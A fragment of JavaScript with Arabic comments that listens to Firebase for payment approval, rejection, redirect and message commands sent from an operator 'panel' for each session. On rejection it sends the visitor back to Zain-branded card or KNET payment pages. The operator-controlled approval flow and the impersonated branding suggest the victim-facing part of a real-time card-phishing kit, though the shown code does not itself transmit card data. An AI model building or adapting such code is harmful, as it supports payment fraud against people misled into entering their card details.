    // ---- مصدر احتياطي: RTDB commands/{sessionId} (اللوحة القديمة) ----
    const cmdRef = rtd.ref('commands/' + sessionId);

    // تجاهل القيمة الأولى (الحالة القديمة) — نستجيب فقط للأوامر الجديدة اللاحقة
    let __firstApprovalSnap = true;
    let __firstRejectionSnap = true;

    function cmdMatchesAttempt(cmd) {
      // الأوامر الصادرة من اللوحة تحمل attemptId — نقبلها فقط إذا تطابقت المحاولة
      if (!cmd) return false;
      if (cmd.attemptId && currentAttemptId) return cmd.attemptId === currentAttemptId;
      return true; // أوامر قديمة بلا attemptId لا نعتمد عليها إلا عند وجود محاولة نشطة
    }

    cmdRef.child('approval').on('value', (snap) => {
      if (__firstApprovalSnap) { __firstApprovalSnap = false; return; }
      const cmd = snap.val();
      if (cmd && cmd.action === 'APPROVE_PAYMENT' && !window.__approvalHandled && cmdMatchesAttempt(cmd)) {
        window.__approvalHandled = true;
        if (__lastDecision !== 'approved') {
          __lastDecision = 'approved';
          if (typeof callbacks.onApproval === 'function') callbacks.onApproval(cmd);
        }
      }
    });

    cmdRef.child('rejection').on('value', (snap) => {
      if (__firstRejectionSnap) { __firstRejectionSnap = false; return; }
      const cmd = snap.val();
      if (cmd && cmd.action === 'REJECT_PAYMENT' && !window.__rejectionHandled && cmdMatchesAttempt(cmd)) {
        window.__rejectionHandled = true;
        if (__lastDecision !== 'rejected') {
          __lastDecision = 'rejected';
          if (typeof callbacks.onRejection === 'function') callbacks.onRejection(cmd);
        }
      }
    });

    // التوجيه يُدار عبر القناة الموحّدة أدناه (تعمل في كل الصفحات وتدعم
    // Firestore و RTDB معاً) — هنا نكتفي بتسجيل رد النداء إن قدّمه الصفحة.
    if (typeof callbacks.onRedirect === 'function') window.__onRedirectCallback = callbacks.onRedirect;

    rtd.ref('messages/' + sessionId).on('child_added', (snap) => {
      const msg = snap.val();
      if (msg && typeof callbacks.onMessage === 'function') callbacks.onMessage(msg);
    });
  };

  // إعادة المحاولة: بدء محاولة جديدة (attemptId جديد) وتصفير القرار،
  // ثم إعادة التوجيه إلى صفحة إدخال بيانات الدفع (البطاقة أو KNET)
  // — الوجهة تُحدَّد تلقائياً من اسم الصفحة الحالية:
  //   verification.html / knet.html (KNET) → knet.html ، غيرها → card-payment.html
  window.clearRejection = function () {
    window.startNewAttempt('pay');
    const path = window.location.pathname || '';
    const dest = (/knet/i.test(path) || /verification/i.test(path)) ? 'knet.html' : 'card-payment.html';
    try { sessionStorage.setItem('zain_back_from_reject', '1'); } catch (e) {}
    window.location.href = dest;
  };

  // ابدأ الجلسة بعد التأكد من المصادقة (قواعد أمان Firestore تتطلب تسجيل دخول للكتابة في customers)
  // القناة تعمل في كل صفحة بمجرّد جاهزية المصادقة (قواعد Firebase ترفض غير المسجّل)
  window.ensureAuthReady().then(function () {
    window.installRedirectChannel();
    window.initFirebaseSession();
  });
})();
